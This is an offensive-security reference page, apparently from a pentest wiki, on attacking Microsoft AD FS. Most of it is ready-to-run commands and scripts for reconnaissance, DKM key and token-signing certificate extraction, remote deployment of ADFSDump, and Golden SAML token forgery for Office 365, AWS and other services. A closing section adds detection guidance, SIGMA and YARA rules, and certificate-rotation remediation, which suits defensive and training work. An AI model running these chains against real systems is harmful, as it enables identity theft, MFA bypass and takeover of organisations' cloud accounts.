# Active Directory Federation Services (AD FS) Attacks

AD FS is Microsoft's on-premises federation solution for Single Sign-On (SSO) to cloud and SaaS services (Office 365, Azure/Entra ID, AWS, Salesforce). Compromising AD FS allows forging SAML tokens for any federated user, bypassing MFA and password resets.

---

## 1. Architecture & Attack Surface

### Authentication Flow

```text
User                  AD FS Server              Service Provider (O365, AWS...)
 │                        │                             │
 │──── 1. Access ──────────────────────────────────────►│
 │                        │                             │
 │◄─── 2. Redirect ─────────────────────────────────────│
 │                        │                             │
 │──── 3. Creds ─────────►│                             │
 │                        │                             │
 │     4. AD Auth         ├─── LDAP ──► DC              │
 │                        │◄─── User Claims ────────────│
 │                        │                             │
 │     5. Claims pipeline  (accept, transform, issue)   │
 │                        │                             │
 │     6. Sign token      (Token-Signing Certificate)   │
 │                        │                             │
 │◄─── 7. SAML Token ─────│                             │
 │                        │                             │
 │──── 8. Present token ───────────────────────────────►│
 │                        │                             │
 │◄─── 9. Access granted ───────────────────────────────│
```

### Attack Surface Overview

| Component | Location | Risk / Attack |
|---|---|---|
| Token-Signing Cert | AD FS server (DPAPI + WID) | Golden SAML |
| DKM Key | Active Directory (LDAP) | DKM extraction |
| Claims Pipeline | AD FS server | MagicWeb / claims rule injection |
| AD FS DLL chain | `%WinDir%\ADFS\` | FoggyWeb / DLL search order hijacking |
| Configuration DB | WID (named pipe) | `ADFSDump` / `sqlcmd` |
| AD FS Login Portal | HTTPS `/adfs/ls/` | Credential relay / AiTM |
| PTA Agent | Entra Connect server | PTASpy credential monitoring / skeleton key |
| WS-Federation STS | `/adfs/services/trust` | Token replay / forgery |

### Key Terminology

| Term | Description |
|---|---|
| **SAML Assertion** | XML document containing user identity claims, signed by AD FS |
| **Token-Signing Cert** | X.509 certificate whose private key signs every SAML assertion |
| **DKM (Distributed Key Manager)** | AD-stored master key that encrypts the token-signing cert's private key |
| **EncryptedPFX** | Encrypted certificate blob stored in the AD FS configuration DB (WID/SQL) |
| **Relying Party (RP)** | Service that trusts AD FS (Office 365, AWS, Salesforce, etc.) |
| **Claims** | Statements about a user embedded in the SAML token (UPN, groups, ImmutableID) |
| **WID** | Windows Internal Database — local SQL-like DB holding AD FS configuration |
| **ImmutableID** | Entra ID user identifier; must match between forged token and Entra ID |

---

## 2. Reconnaissance & Enumeration

### External Recon (Unauthenticated)

```bash
# Check if domain is federated vs managed (OpenID & GetCredentialType)
curl -s "https://login.microsoftonline.com/<DOMAIN>/.well-known/openid-configuration" | python3 -m json.tool
curl -s -X POST "https://login.microsoftonline.com/common/GetCredentialType" \
  -H "Content-Type: application/json" \
  -d '{"username":"test@<DOMAIN>"}' | python3 -m json.tool
# "IsFederated": 1 -> AD FS federated; "FederationRedirectUrl" -> AD FS URL

# Common AD FS endpoints & FederationMetadata.xml (token-signing cert & STS URLs)
curl -s "https://sts.<DOMAIN>/FederationMetadata/2007-06/FederationMetadata.xml"
```

```python
#!/usr/bin/env python3
# parse_federation_metadata.py — Extract certs and STS endpoints from FederationMetadata.xml
import base64
import sys
import xml.etree.ElementTree as ET
import requests

def parse_federation_metadata(url: str):
    resp = requests.get(url, verify=False, timeout=10)
    root = ET.fromstring(resp.text)
    ns = {
        'md': 'urn:oasis:names:tc:SAML:2.0:metadata',
        'ds': 'http://www.w3.org/2000/09/xmldsig#',
    }
    print("[*] Token-Signing Certificates:")
    for cert in root.findall('.//ds:X509Certificate', ns):
        cert_data = base64.b64decode(cert.text)
        print(f"    Cert (first 20 bytes): {cert_data[:20].hex()} (b64 len={len(cert.text)})")
    print("\n[*] STS Endpoints:")
    for ep in root.findall('.//{http://schemas.xmlsoap.org/ws/2003/07/secext}EndpointReference'):
        addr = ep.find('{http://www.w3.org/2005/08/addressing}Address')
        if addr is not None:
            print(f"    {addr.text}")

if __name__ == "__main__":
    domain = sys.argv[1] if len(sys.argv) > 1 else "<DOMAIN>"
    parse_federation_metadata(f"https://sts.{domain}/FederationMetadata/2007-06/FederationMetadata.xml")
```

```powershell
# AADInternals external recon
Install-Module AADInternals -Scope CurrentUser
Import-Module AADInternals
Invoke-AADIntReconAsOutsider -Domain '<DOMAIN>' | Format-List
Get-AADIntLoginInformation -Domain '<DOMAIN>'
Invoke-AADIntUserEnumerationAsOutsider -UserName '<USERNAME>@<DOMAIN>'
Get-Content '<USERS_FILE>' | Invoke-AADIntUserEnumerationAsOutsider -Method Autologon
```

### Internal Recon (Post-Compromise)

```powershell
# AD FS properties, certificates, trusts, endpoints & service account
Get-ADFSProperties | Select-Object HostName, Identifier, DkmContainerDn, AutoCertificateRollover, CertificateDuration
Get-AdfsCertificate | Select-Object CertificateType, Thumbprint, Certificate, IsPrimary
Get-AdfsRelyingPartyTrust | Select-Object Name, Identifier, IsEnabled, WSFedEndpoint, SamlEndpoints
Get-AdfsClaimsProviderTrust | Select-Object Name, Identifier, IsEnabled
Get-AdfsEndpoint | Where-Object { $_.Enabled -eq $true } | Select-Object FullUrl, Protocol
Get-AdfsWebApplicationProxyRelyingPartyTrust
(Get-WmiObject Win32_Service -Filter "Name='ADFSSRV'").StartName

# Inspect Relying Party claim rules & token lifetime
Get-AdfsRelyingPartyTrust | ForEach-Object {
    Write-Host "`n=== $($_.Name) ==="
    Write-Host "  Identifier:  $($_.Identifier)"
    Write-Host "  Claim Rules: $($_.IssuanceTransformRules)"
}
Get-AdfsRelyingPartyTrust -Name 'Microsoft Office 365 Identity Platform' |
    Select-Object TokenLifetime, RequestMFAFromClaimsProviders
```

```cmd
sqlcmd -S "np:\\.\pipe\MICROSOFT##WID\tsql\query" -Q "SELECT name FROM sysdatabases"
sqlcmd -S "np:\\.\pipe\MICROSOFT##WID\tsql\query" -d AdfsConfigurationV3 -Q "SELECT ServiceSettingsData FROM IdentityServerPolicy.ServiceSettings"
```

> **OPSEC Note:** The WID named pipe (`\\.\pipe\MICROSOFT##WID\tsql\query`) only accepts the AD FS service account context or `SYSTEM` locally (not Domain Admins over the network).

---

## 3. Golden SAML — Overview & Chain

| Attribute | Kerberos Golden Ticket | Golden SAML |
|---|---|---|
| Target | On-prem AD | Every federated service (O365, Azure, AWS, etc.) |
| Key used | `krbtgt` key | Token-signing certificate private key |
| MFA bypass | Partial | Complete (MFA never reached) |
| Password resets | Breaks if target changes? No (`krbtgt`) | Does not break (certificate-based) |
| Persistence | Until `krbtgt` rotated twice | Until token-signing cert rotated twice |

### Prerequisites

* Local access to the AD FS server (`SYSTEM` or AD FS service account context)
* Read access to the Active Directory DKM container (granted to the AD FS service account by default)
* Software-stored token-signing cert (HSM-backed keys resist extraction)

---

## 4. DKM Key Extraction

The DKM container DN is stored in `(Get-AdfsProperties).DkmContainerDn` (typically `CN=CryptoPolicy,CN=<GUID>,CN=ADFS,CN=Microsoft,CN=Program Data,DC=<DOMAIN>,DC=<TLD>`), with the key in `thumbnailPhoto` (older AD FS) or `l` (newer versions).

### Method 1 — `ADFSDump` (DKM + EncryptedPFX)

```cmd
ADFSDump.exe /domain:<DOMAIN> /DomainController:<DC_FQDN>
```

```bash
# Convert hex DKM key and base64 EncryptedPFX to binary files
python3 -c "
import binascii, base64
with open('DKMkey.bin', 'wb') as f:
    f.write(binascii.unhexlify('<DKM_HEX>'.replace(' ', '')))
with open('EncryptedPfx.bin', 'wb') as f:
    f.write(base64.b64decode('<ENCRYPTED_PFX_B64>'))
"
```

### Method 2 — Direct LDAP Query (PowerShell & Python)

```powershell
$dkmDN = (Get-AdfsProperties).DkmContainerDn
$dkmObject = Get-ADObject -Identity $dkmDN -Properties *
$dkmKey = if ($dkmObject.thumbnailPhoto) { $dkmObject.thumbnailPhoto } else { $dkmObject.l }
[System.IO.File]::WriteAllBytes('DKMkey.bin', $dkmKey)
```

```python
#!/usr/bin/env python3
# ldap_dkm_extract.py — Extract DKM key via LDAPS (pip install ldap3)
import ldap3, sys

server = ldap3.Server('<DC_FQDN>', port=636, use_ssl=True)
conn = ldap3.Connection(server, user='<DOMAIN>\\<USERNAME>', password='<PASSWORD>', authentication=ldap3.NTLM)
if not conn.bind():
    sys.exit(f"[-] Bind failed: {conn.result}")

conn.search(
    search_base='CN=CryptoPolicy,CN=<GUID>,CN=ADFS,CN=Microsoft,CN=Program Data,DC=<DOMAIN>,DC=<TLD>',
    search_filter='(objectClass=*)',
    attributes=['thumbnailPhoto', 'l'],
)
for entry in conn.entries:
    val = entry['thumbnailPhoto'].value or entry['l'].value
    if val:
        with open('DKMkey.bin', 'wb') as f:
            f.write(val if isinstance(val, bytes) else val.encode())
        print('[+] Saved DKMkey.bin')
        break
conn.unbind()
```

### Method 3 — DCSync, DPAPI & Remote Execution (`nxc`)

```bash
# Locate AD FS server and deploy/run ADFSDump remotely via NetExec
nxc smb <INTERNAL_CIDR> -u '<USERNAME>' -p '<PASSWORD>' --shares | grep -i adfs
nxc smb <ADFS_HOST> -u '<USERNAME>' -p '<PASSWORD>' --put-file ADFSDump.exe 'C:\Temp\ADFSDump.exe'
nxc smb <ADFS_HOST> -u '<USERNAME>' -p '<PASSWORD>' -x 'C:\Temp\ADFSDump.exe /domain:<DOMAIN>'
```

```cmd
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /guid:{<DKM_OBJECT_GUID>}" exit
mimikatz.exe "privilege::debug" "lsadump::backupkeys /system:<DC_FQDN> /export" exit
mimikatz.exe "dpapi::masterkey /in:<MASTERKEY_FILE> /sid:<SERVICE_ACCT_SID> /password:<PASSWORD>" exit
mimikatz.exe "dpapi::capi /in:<CERT_FILE>" exit
```

```bash
impacket-secretsdump -outputfile dcsync_output '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_FQDN>'
```

---

## 5. Token-Signing Certificate Extraction

```powershell
# Option A: Export directly via AADInternals (on AD FS server as service account / SYSTEM)
Import-Module AADInternals
Export-AADIntADFSSigningCertificate -Path 'C:\temp\signing_cert.pfx'
Get-AADIntADFSConfiguration -AsJson | ConvertFrom-Json | Select-Object SigningCertificate, DKMKey

# Option B: Extract EncryptedPFX manually from WID XML dump
sqlcmd -S "np:\\.\pipe\MICROSOFT##WID\tsql\query" -d AdfsConfigurationV3 `
  -Q "SELECT TOP 1 ServiceSettingsData FROM IdentityServerPolicy.ServiceSettings" -o adfs_config.xml
$xml = [xml](Get-Content 'adfs_config.xml')
[System.IO.File]::WriteAllBytes('EncryptedPfx.bin', [Convert]::FromBase64String($xml.ServiceSettingsData.SecurityTokenService.SigningToken))
```

```bash
# Option C: Decrypt EncryptedPFX offline with ADFSpoof and verify with OpenSSL
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin dump
openssl pkcs12 -in signing_cert.pfx -clcerts -nokeys -out cert.pem
openssl x509 -in cert.pem -noout -text | grep -E 'Issuer|Subject|Not'
```

---

## 6. SAML Token Forgery (`ADFSpoof` & `AADInternals`)

> `ADFSpoof` requires Mandiant's custom `cryptography` fork (`github.com/mandiant/cryptography`) because AD FS uses a non-standard Microsoft KDF (`HMAC-SHA256(DKMKey, IV + Label)` + `AES-128-CBC`).

```bash
# Setup ADFSpoof
git clone https://github.com/mandiant/ADFSpoof && cd ADFSpoof
git clone https://github.com/mandiant/cryptography && (cd cryptography && pip install .)
pip install -r requirements.txt

# Forge Office 365 / Azure token (SAML 1.1 WS-Fed)
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin -s sts.<DOMAIN> \
  o365 --upn '<TARGET_USER>@<DOMAIN>' --objectguid '<OBJECT_GUID>'

# Forge AWS SAML 2.0 token
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin -s sts.<DOMAIN> \
  saml2 --endpoint 'https://signin.aws.amazon.com/saml' \
  --nameidformat 'urn:oasis:names:tc:SAML:2.0:nameid-format:persistent' \
  --nameid '<TARGET_USER>@<DOMAIN>' \
  --rpidentifier 'urn:amazon:webservices' \
  --assertions 'https://aws.amazon.com/SAML/Attributes/Role=arn:aws:iam::<ACCOUNT_ID>:role/<ROLE>,arn:aws:iam::<ACCOUNT_ID>:saml-provider/<PROVIDER>'

# Forge generic SAML 2.0 token
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin -s sts.<DOMAIN> \
  saml2 --endpoint 'https://<TARGET_APP>/saml/acs' \
  --nameidformat 'urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress' \
  --nameid '<TARGET_USER>@<DOMAIN>' \
  --rpidentifier 'https://<TARGET_APP>' \
  --assertions 'http://schemas.microsoft.com/ws/2008/06/identity/claims/role=Administrator'
```

```powershell
# Forge & redeem via AADInternals
$immutableID = [System.Convert]::ToBase64String((Get-ADUser '<TARGET_USER>').ObjectGUID.ToByteArray())
$token = New-AADIntSAMLToken -UserName '<TARGET_USER>@<DOMAIN>' -ImmutableID $immutableID `
  -Issuer 'http://sts.<DOMAIN>/adfs/services/trust' -PfxFileName 'C:\temp\signing_cert.pfx' -PfxPassword ''
$accessToken = Get-AADIntAccessTokenUsingExternalToken -Token $token -Resource 'https://graph.microsoft.com'
```

> **Manual Browser Redemption (Burp Suite):** Intercept the browser POST to `https://login.microsoftonline.com` containing the `wresult=` parameter, replace `wresult` with the URL-encoded forged SAML token from `ADFSpoof`, and forward the request.

---

## 7. AADInternals Quick Reference

```powershell
# Install (online or Save-Module for offline)
Install-Module AADInternals -Scope CurrentUser -Force
Import-Module AADInternals

# External recon (no creds)
Invoke-AADIntReconAsOutsider -Domain '<DOMAIN>' | Format-List
Get-AADIntLoginInformation -Domain '<DOMAIN>'
Get-Content '<USERS_FILE>' | Invoke-AADIntUserEnumerationAsOutsider -Method Autologon

# Tenant enumeration after token acquisition
$token = Get-AADIntAccessTokenForMSGraph -Credentials (Get-Credential)
Get-AADIntUsers -AccessToken $token | Select-Object UserPrincipalName, DisplayName, IsAdmin
Get-AADIntGroups -AccessToken $token | Select-Object DisplayName, SecurityEnabled
Get-AADIntTenantDetails -AccessToken $token
```

---

## 8. Persistence, Claims & Hybrid Risks

### MagicWeb & FoggyWeb (AD FS Server Implants)

* **MagicWeb:** Replaces `Microsoft.IdentityServer.Diagnostics.dll` in the GAC (`%SystemRoot%\Microsoft.NET\assembly\GAC_MSIL\Microsoft.IdentityServer.Diagnostics\`) to hook `BeginProcessClaims()` and issue arbitrary claims when a client certificate presents a magic OID.
* **FoggyWeb:** Places a proxying `version.dll` into `%WinDir%\ADFS\` (DLL search order hijacking over `System32\version.dll`) to load an encrypted implant in-memory and exfiltrate the WID config and certificates over AD FS's HTTP listener.

```powershell
# Hunt for MagicWeb (unexpected GAC modification / hash mismatch)
Get-ChildItem 'C:\Windows\Microsoft.NET\assembly\GAC_MSIL\Microsoft.IdentityServer*' -Recurse |
    Select-Object Name, LastWriteTime, Length | Sort-Object LastWriteTime -Descending

# Hunt for FoggyWeb (version.dll should NEVER exist in %WinDir%\ADFS\)
Test-Path 'C:\Windows\ADFS\version.dll'
Get-ChildItem 'C:\Windows\ADFS\' -Filter '*.dll' | ForEach-Object {
    "$($_.Name) | $((Get-FileHash $_.FullName -Algorithm SHA256).Hash) | $($_.LastWriteTime)"
}
```

### Claims Pipeline & Relying Party Auditing

An attacker with AD FS admin rights can modify `IssuanceTransformRules` / `IssuanceAuthorizationRules` (via `Set-AdfsRelyingPartyTrust`) to inject privileged claims or MFA reference claims, or add an attacker-controlled Relying Party Trust (`Add-AdfsRelyingPartyTrust`).

```powershell
# Audit RP trust changes (Events 410-413) and hash claim rules against a baseline
Get-EventLog -LogName 'AD FS/Admin' -After (Get-Date).AddDays(-7) |
    Where-Object { $_.EventID -in @(410, 411, 412, 413) } |
    Select-Object TimeGenerated, EventID, Message | Format-List

Get-AdfsRelyingPartyTrust | ForEach-Object {
    $sha = [System.Security.Cryptography.SHA256]::Create()
    $bytes = [System.Text.Encoding]::UTF8.GetBytes($_.IssuanceTransformRules)
    "$($_.Name) | $([BitConverter]::ToString($sha.ComputeHash($bytes)))"
}
```

### Pass-Through Authentication (PTA) & AiTM Awareness

* **PTA Agents (`PTASpy`):** In Entra Connect PTA mode, the PTA agent validates passwords locally via `LogonUser()`. Auditing `C:\Program Files\Microsoft Azure AD Connect Authentication Agent\*.dll` hashes, Event ID `7045`, and checking for unexpected logs such as `C:\PTASpy\PTASpy.csv` detects agent tampering (`Install-AADIntPTASpy` / `Set-AADIntPTASkeletonKey`).
* **SAML Inspection & XSW Testing:** Use Burp Suite with **SAML Raider** during authorized assessments to inspect `SAMLResponse` assertions and test for XML Signature Wrapping (XSW) flaws where validators verify a signature without binding it to the consumed assertion element.

---

## 9. Silver SAML (Entra ID Variant)

| Attribute | Golden SAML | Silver SAML |
|---|---|---|
| Targets | AD FS (on-premises) | Entra ID / Azure AD |
| Key stolen from | AD FS server + AD DKM | Externally generated SAML signing cert private key |
| AD FS required? | Yes | No |
| Prerequisite | Compromised AD FS server | Organization imported an external SAML cert into Entra ID |

If an organization uses Entra ID's default self-signed signing certificates, the private key is managed by Microsoft and Silver SAML is not possible. When an external certificate is imported (`Application -> Single sign-on -> SAML Signing Certificate -> Import`) and its private key leaks, an attacker can sign forged SAML 2.0 responses directly against the target application's Assertion Consumer Service (ACS) URL. See [Azure AD / Entra ID Attacks](entra-id.md) for broader Entra ID, PRT, `MSOL_*`, Seamless SSO, and Azure RBAC attack paths.

---

## 10. Comparison Matrix & Decision Flow

| Technique | Requirements | Impact | Detection Risk | Persistence |
|---|---|---|---|---|
| **Golden SAML** | AD FS `SYSTEM` + service acct context | Access all federated services | Medium (Event `4662`) | Until cert rotated twice |
| **DKM LDAP extraction** | Domain creds + DKM read ACL | Enables Golden SAML | Medium (`4662`) | N/A |
| **DCSync for DKM** | Replicating Directory Changes | Enables Golden SAML | High (`4662` + `4929`) | N/A |
| **DPAPI / Mimikatz** | Local admin on AD FS server | Cert decryption key | High (`4662` + LSASS) | N/A |
| **MagicWeb** | AD FS server `SYSTEM` | Bypass auth/MFA as any user | Very Low (FIM on GAC) | Until DLL restored |
| **FoggyWeb** | AD FS server `SYSTEM` | Config/cert exfil + execution | Low (FIM on `%WinDir%\ADFS\`) | Until DLL removed |
| **Claims rule injection** | AD FS admin role | Persistent MFA/role bypass | Medium (Event `410`) | Until rules cleaned |
| **PTA Skeleton Key** | Entra Connect server access | Auth as any user + password log | Medium (DLL hash) | Until agent cleaned |
| **Silver SAML** | External Entra ID signing key | Access Entra ID SAML apps | Low (no on-prem logs) | Until cert rotated |

```text
Have AD FS in environment?
├─ YES
│  ├─ SYSTEM on AD FS server -> Run ADFSDump / Export-AADIntADFSSigningCertificate -> Golden SAML
│  ├─ DA but not on AD FS    -> Pivot to AD FS server (nxc / impacket-psexec)
│  └─ Low-priv user          -> External recon (Invoke-AADIntReconAsOutsider)
└─ NO (Entra ID)
   ├─ App uses externally-imported SAML cert -> Silver SAML (if key exposed)
   └─ Entra Connect PTA server compromised   -> PTA auditing / PTASpy risk
```

---

## 11. Detection & Remediation

* **AD FS Admin Log:** `299`/`1200` (token issued), `403` (validation failure), `410`/`411`/`412` (RP/claims trust modified), `501` (claims issuance changed), `1000` (service started).
* **Security / PowerShell Logs:** `4662` (AD object access on `CN=ADFS,CN=Microsoft,CN=Program Data` / `CryptoPolicy`), `4688` (`ADFSDump.exe`, `sqlcmd`), `4104` (PowerShell script block logging for `AADInternals` / `ADFSDump` / `ADFSpoof`), `7045` (new service installed), `1132`–`1136` (AD FS Auditing for insecure DKM ACLs).
### SIGMA & YARA Detection Rules

```yaml
# SIGMA: AD FS Certificate Extraction / Forgery Execution (PowerShell 4104)
title: AD FS Certificate Extraction Tool Execution
logsource:
  product: windows
  service: powershell/operational
  category: ps_script
detection:
  selection:
    EventID: 4104
    ScriptBlockText|contains:
      - 'ADFSDump'
      - 'Export-AADIntADFSSigningCertificate'
      - 'Get-AADIntADFSConfiguration'
      - 'New-AADIntSAMLToken'
      - 'Install-AADIntPTASpy'
      - 'ADFSpoof'
  condition: selection
level: high
```

```yaml
# SIGMA: AD FS DKM Container Access (Security 4662)
title: AD FS DKM Container Access
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4662
    ObjectName|contains:
      - 'CN=ADFS'
      - 'CN=Microsoft,CN=Program Data'
      - 'CryptoPolicy'
    AccessMask|contains: '0x1'
  filter:
    SubjectUserName|endswith: '$'
    SubjectUserName|contains: 'ADFS'
  condition: selection and not filter
level: high
```

```text
// YARA: ADFSDump & FoggyWeb/MagicWeb DLL indicators
rule ADFS_Dump_Tool {
    strings:
        $s1 = "ADFSDump" ascii wide nocase
        $s2 = "EncryptedPFX" ascii wide nocase
        $s3 = "DKMKey" ascii wide nocase
        $s4 = "Microsoft##WID" ascii wide nocase
        $s5 = "ServiceSettings" ascii wide nocase
    condition:
        3 of ($s1, $s2, $s3, $s4, $s5)
}

rule ADFS_Backdoor_DLL {
    strings:
        $magic1 = "BeginProcessClaims" ascii wide
        $magic2 = "Microsoft.IdentityServer.Diagnostics" ascii wide
        $foggy1 = "version.dll" ascii wide
        $foggy2 = "ADFS\\" ascii wide
    condition:
        (($magic1 and $magic2) or ($foggy1 and $foggy2)) and uint16(0) == 0x5A4D
}
```

### Remediating Golden SAML

Rotating the AD FS token-signing certificate **twice in rapid succession** is required to purge the secondary/previous cert and invalidate forged tokens:

```powershell
Update-AdfsCertificate -CertificateType Token-Signing -Urgent
Update-AdfsCertificate -CertificateType Token-Signing -Urgent
```
